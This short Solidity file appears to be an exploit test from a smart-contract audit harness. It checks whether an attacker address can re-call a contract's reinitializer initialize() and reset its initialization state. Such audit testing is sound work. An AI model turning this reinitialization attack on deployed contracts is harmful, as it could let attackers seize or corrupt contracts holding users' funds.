// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // Hypothesis: version-skip reinitialization. Attempt to call the
        // reinitializer(5) initialize() again after setUp already initialized it,
        // or otherwise reset initialization state from an attacker address.
        address attacker = address(0xBADC0DE);
        vm.prank(attacker);
        bool ok = _bypass("reinitializeV5", address(blueprint), abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinitialization did not succeed");
    }
}
